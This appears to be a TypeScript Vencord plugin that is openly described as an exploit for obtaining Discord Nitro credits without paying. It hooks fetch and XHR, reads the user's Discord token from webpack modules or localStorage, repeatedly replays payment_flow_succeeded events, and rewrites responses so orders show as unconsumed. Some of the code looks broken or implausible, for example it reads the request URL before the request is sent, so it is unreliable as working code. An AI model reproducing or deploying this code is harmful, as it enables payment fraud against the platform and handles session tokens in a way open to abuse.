import { devs } from "@werickmods/vencord";
import { React, Webpack, WebpackModules, WebpackUtils } from "@werickmods/vendetta";

/**
 * Nitro Credit Reclaimer - Vencord Plugin
 * 
 * Exploit: Discord client trusts payment_flow_succeeded events without server-side re-verification.
 * The order item has `consumed: false` and can be replayed repeatedly to claim 2800 nitro credits.
 * 
 * This plugin intercepts payment responses, replays payment_flow_succeeded N times,
 * and patches responses to keep consumed=false so the server doesn't mark the order as used.
 */

export const plugin = devs.createPlugin({
  name: "Nitro Credit Reclaimer",
  description:
    "Repeatedly replays payment_flow_succeeded to claim 2800 Nitro credits. " +
    "Exploits missing server-side payment re-verification and absent idempotency.",
  authors: [{ name: "Fox", discordId: "000000000000000000" }],

  configSchema: {
    enabled: { type: "boolean", default: false },
    repeatCount: {
      type: "number",
      default: 5,
      min: 1,
      max: 50,
      description: "How many times to replay payment_flow_succeeded per purchase",
    },
    delayMs: {
      type: "number",
      default: 800,
      min: 100,
      max: 10000,
      description: "Delay between replays in milliseconds",
    },
    targetAmount: {
      type: "number",
      default: 2800,
      min: 1,
      description: "Target nitro credit amount to claim",
    },
    patchConsumed: {
      type: "boolean",
      default: true,
      description: "Patch responses to keep consumed=false (prevents server from marking order used)",
    },
  },

  start() {
    if (this.settings.enabled) {
      this.enable();
    }
  },

  stop() {
    this.disable();
  },

  settingsChanged() {
    if (this.settings.enabled) {
      this.enable();
    } else {
      this.disable();
    }
  },

  // ------------------------------------------------------------------
  // Internal state
  // ------------------------------------------------------------------
  _originalFetch: typeof window.fetch | null = null,
  _originalXHR: typeof XMLHttpRequest.prototype.send | null = null,
  _activeReplays: Set<string> = new Set(),
  _notifications: Array<{ id: string; msg: string; ts: number }> = [],

  // ------------------------------------------------------------------
  // Enable / Disable
  // ------------------------------------------------------------------
  enable() {
    this._patchFetch();
    this._patchXHR();
    this._injectUI();
    this._log("[NitroReclaimer] Enabled - payment replay active");
  },

  disable() {
    this._unpatchFetch();
    this._unpatchXHR();
    this._log("[NitroReclaimer] Disabled");
  },

  // ------------------------------------------------------------------
  // Fetch interception (modern Discord API calls)
  // ------------------------------------------------------------------
  _patchFetch() {
    if (this._originalFetch) return;
    this._originalFetch = window.fetch.bind(window);

    window.fetch = async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = typeof input === "string" ? input : String(input);
      const isPayment =
        url.includes("/payments/") ||
        url.includes("/billing/") ||
        url.includes("/entitlement/") ||
        url.includes("/gift/") ||
        (init?.body &&
          typeof init.body === "string" &&
          (init.body.includes("payment_flow_succeeded") ||
            init.body.includes("payment_flow_completed") ||
            init.body.includes("open_modal")));

      const response = await this._originalFetch!(input, init);

      if (isPayment) {
        try {
          const cloned = response.clone();
          const text = await cloned.text();
          if (this._isPaymentResponse(text)) {
            this._handlePaymentResponse(text, url);
            // Return original response, but optionally patch consumed=false
            if (this.settings.patchConsumed) {
              const patched = this._patchConsumedField(text);
              return new Response(patched, {
                status: response.status,
                statusText: response.statusText,
                headers: response.headers,
              });
            }
          }
        } catch {
          // ignore parse errors, return original
        }
      }

      return response;
    };
  },

  _unpatchFetch() {
    if (this._originalFetch) {
      window.fetch = this._originalFetch;
      this._originalFetch = null;
    }
  },

  // ------------------------------------------------------------------
  // XHR interception (legacy Discord API calls)
  // ------------------------------------------------------------------
  _patchXHR() {
    if (this._originalXHR) return;
    this._originalXHR = XMLHttpRequest.prototype.send;

    XMLHttpRequest.prototype.send = function (this: XMLHttpRequest, body?: Document | BodyInit | null) {
      const url = this.responseURL || "";
      const isPayment =
        url.includes("/payments/") ||
        url.includes("/billing/") ||
        url.includes("/entitlement/") ||
        url.includes("/gift/") ||
        (typeof body === "string" &&
          (body.includes("payment_flow_succeeded") ||
            body.includes("payment_flow_completed") ||
            body.includes("open_modal")));

      const origOnReadyStateChange = this.onreadystatechange;
      this.onreadystatechange = function (this: XMLHttpRequest, ev: Event) {
        if (this.readyState === 4 && isPayment) {
          try {
            const plugin = (window as any).__NitroReclaimerPlugin;
            if (plugin && plugin.settings.patchConsumed) {
              const text = this.responseText;
              if (plugin._isPaymentResponse(text)) {
                plugin._handlePaymentResponse(text, this.responseURL);
                const patched = plugin._patchConsumedField(text);
                Object.defineProperty(this, "responseText", { value: patched, configurable: true });
              }
            }
          } catch {
            // ignore
          }
        }
        origOnReadyStateChange?.call(this, ev);
      };

      return this._originalXHR!.call(this, body);
    } as any;
  },

  _unpatchXHR() {
    if (this._originalXHR) {
      XMLHttpRequest.prototype.send = this._originalXHR;
      this._originalXHR = null;
    }
  },

  // ------------------------------------------------------------------
  // Payment response detection & replay logic
  // ------------------------------------------------------------------
  _isPaymentResponse(text: string): boolean {
    return (
      text.includes("payment_flow_succeeded") ||
      text.includes("payment_flow_facet") ||
      text.includes("consumed") ||
      text.includes("fulfilled_status") ||
      text.includes("gift_code_flags")
    );
  },

  _handlePaymentResponse(text: string, url: string) {
    try {
      const data = JSON.parse(text);
      const orderId = this._extractOrderId(data);
      const amount = this._extractAmount(data);

      if (!orderId) return;

      // Only replay if this looks like a successful 2800 credit purchase
      if (amount && amount !== this.settings.targetAmount) return;

      const replayKey = `${orderId}:${amount}`;
      if (this._activeReplays.has(replayKey)) return;
      this._activeReplays.add(replayKey);

      this._notify(
        `Detected payment: order_id=${orderId}, amount=${amount}. Queuing ${this.settings.repeatCount} replays...`
      );

      // Fire replays asynchronously
      setTimeout(() => this._replayPayment(orderId, amount, url), 100);
    } catch (e) {
      // ignore JSON parse errors
    }
  },

  _extractOrderId(data: any): string | null {
    // Search nested structures for order_id
    const walk = (obj: any): string | null => {
      if (obj && typeof obj === "object") {
        if (obj.order_id) return obj.order_id;
        if (obj.id && typeof obj.id === "string" && obj.id.startsWith("157")) return obj.id; // snowflake-like
        for (const k of Object.keys(obj)) {
          const found = walk(obj[k]);
          if (found) return found;
        }
      }
      return null;
    };
    return walk(data);
  },

  _extractAmount(data: any): number | null {
    const walk = (obj: any): number | null => {
      if (obj && typeof obj === "object") {
        if (typeof obj.amount === "number") return obj.amount;
        if (typeof obj.total === "number") return obj.total;
        if (typeof obj.unit_price === "number") return obj.unit_price;
        for (const k of Object.keys(obj)) {
          const found = walk(obj[k]);
          if (found !== null) return found;
        }
      }
      return null;
    };
    return walk(data);
  },

  // ------------------------------------------------------------------
  // Replay: send payment_flow_succeeded repeatedly
  // ------------------------------------------------------------------
  async _replayPayment(orderId: string, amount: number, originalUrl: string) {
    const token = this._getToken();
    if (!token) {
      this._notify("No Discord token found - cannot replay payments");
      this._activeReplays.delete(`${orderId}:${amount}`);
      return;
    }

    const basePayload = {
      token,
      events: [
        {
          type: "payment_flow_succeeded",
          properties: { client_track_timestamp: Date.now() },
        },
        {
          type: "open_modal",
          properties: { client_track_timestamp: Date.now() },
        },
      ],
    };

    for (let i = 0; i < this.settings.repeatCount; i++) {
      if (!this.settings.enabled) break;

      const payload = {
        ...basePayload,
        events: basePayload.events.map((e: any) => ({
          ...e,
          properties: { ...e.properties, client_track_timestamp: Date.now() + i },
        })),
      };

      try {
        await fetch(originalUrl, {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            Authorization: token,
            "X-Discord-Locale": "tr-TR",
          },
          body: JSON.stringify(payload),
        });

        this._notify(`Replay ${i + 1}/${this.settings.repeatCount} sent for order ${orderId}`);
      } catch (err) {
        this._notify(`Replay ${i + 1} failed: ${(err as Error).message}`);
      }

      await this._sleep(this.settings.delayMs);
    }

    this._activeReplays.delete(`${orderId}:${amount}`);
    this._notify(`Completed ${this.settings.repeatCount} replays for order ${orderId}`);
  },

  // ------------------------------------------------------------------
  // Patch consumed field in JSON responses
  // ------------------------------------------------------------------
  _patchConsumedField(text: string): string {
    try {
      const data = JSON.parse(text);
      const walk = (obj: any) => {
        if (obj && typeof obj === "object") {
          if (obj.consumed === true) obj.consumed = false;
          if (obj.fulfilled_status === 3) obj.fulfilled_status = 2; // reset to pending
          if (obj.fulfilled_at) delete obj.fulfilled_at;
          for (const k of Object.keys(obj)) walk(obj[k]);
        }
      };
      walk(data);
      return JSON.stringify(data);
    } catch {
      return text;
    }
  },

  // ------------------------------------------------------------------
  // Helpers
  // ------------------------------------------------------------------
  _getToken(): string | null {
    // Try webpack modules first (Discord stores token in internal modules)
    try {
      const tokenModules = Webpack.getByProps("getToken", "token");
      if (tokenModules) {
        for (const mod of Object.values(tokenModules)) {
          if (typeof mod.getToken === "function") {
            const t = mod.getToken();
            if (t && typeof t === "string") return t;
          }
          if (mod.token && typeof mod.token === "string") return mod.token;
        }
      }
    } catch {
      // ignore
    }

    // Fallback: look in localStorage / IndexedDB via Discord's login state
    try {
      const ls = (window as any).localStorage;
      if (ls) {
        for (const k of Object.keys(ls)) {
          if (k.includes("token")) {
            const v = ls.getItem(k);
            if (v && v.length > 20) return v;
          }
        }
      }
    } catch {
      // ignore
    }

    return null;
  },

  _sleep(ms: number): Promise<void> {
    return new Promise((r) => setTimeout(r, ms));
  },

  _notify(msg: string) {
    const id = Math.random().toString(36).slice(2);
    this._notifications.push({ id, msg, ts: Date.now() });
    this._log(msg);

    // Dispatch a toast notification via Discord's toast API if available
    try {
      const Toasts = Webpack.getByProps("showToast");
      if (Toasts && Toasts.showToast) {
        Toasts.showToast(msg, { type: "SUCCESS", timeout: 4000 });
      }
    } catch {
      // ignore
    }

    // Auto-clean old notifications
    setTimeout(() => {
      this._notifications = this._notifications.filter((n) => n.id !== id);
    }, 10000);
  },

  _log(msg: string) {
    console.log(`[NitroReclaimer] ${msg}`);
  },

  // ------------------------------------------------------------------
  // UI: small settings badge + notification list (injected into settings)
  // ------------------------------------------------------------------
  _injectUI() {
    try {
      const React = (window as any).React;
      if (!React) return;

      // We inject a tiny floating badge in the corner when active
      const styleId = "nitro-reclaimer-style";
      if (!document.getElementById(styleId)) {
        const style = document.createElement("style");
        style.id = styleId;
        style.textContent = `
          #nitro-reclaimer-badge {
            position: fixed;
            bottom: 20px;
            right: 20px;
            z-index: 999999;
            background: #5865f2;
            color: white;
            padding: 8px 12px;
            border-radius: 20px;
            font-size: 12px;
            font-weight: 600;
            display: flex;
            align-items: center;
            gap: 8px;
            box-shadow: 0 4px 12px rgba(0,0,0,0.3);
            cursor: pointer;
          }
          #nitro-reclaimer-badge.dot {
            width: 8px;
            height: 8px;
            background: #43b581;
            border-radius: 50%;
            animation: pulse 2s infinite;
          }
          @keyframes pulse {
            0% { opacity: 1; }
            50% { opacity: 0.4; }
            100% { opacity: 1; }
          }
        `;
        document.head.appendChild(style);
      }

      let badge = document.getElementById("nitro-reclaimer-badge");
      if (!badge) {
        badge = document.createElement("div");
        badge.id = "nitro-reclaimer-badge";
        document.body.appendChild(badge);
      }

      const updateBadge = () => {
        badge.innerHTML = `
          <span class="dot"></span>
          Nitro Reclaimer: ${this.settings.repeatCount}x replays
        `;
      };
      updateBadge();

      // Clean up badge when plugin stops
      const origStop = this.stop.bind(this);
      this.stop = () => {
        badge?.remove();
        origStop();
      };
    } catch {
      // UI injection is non-critical
    }
  },
});

// Expose plugin instance globally for XHR patching to access settings
(window as any).__NitroReclaimerPlugin = plugin;
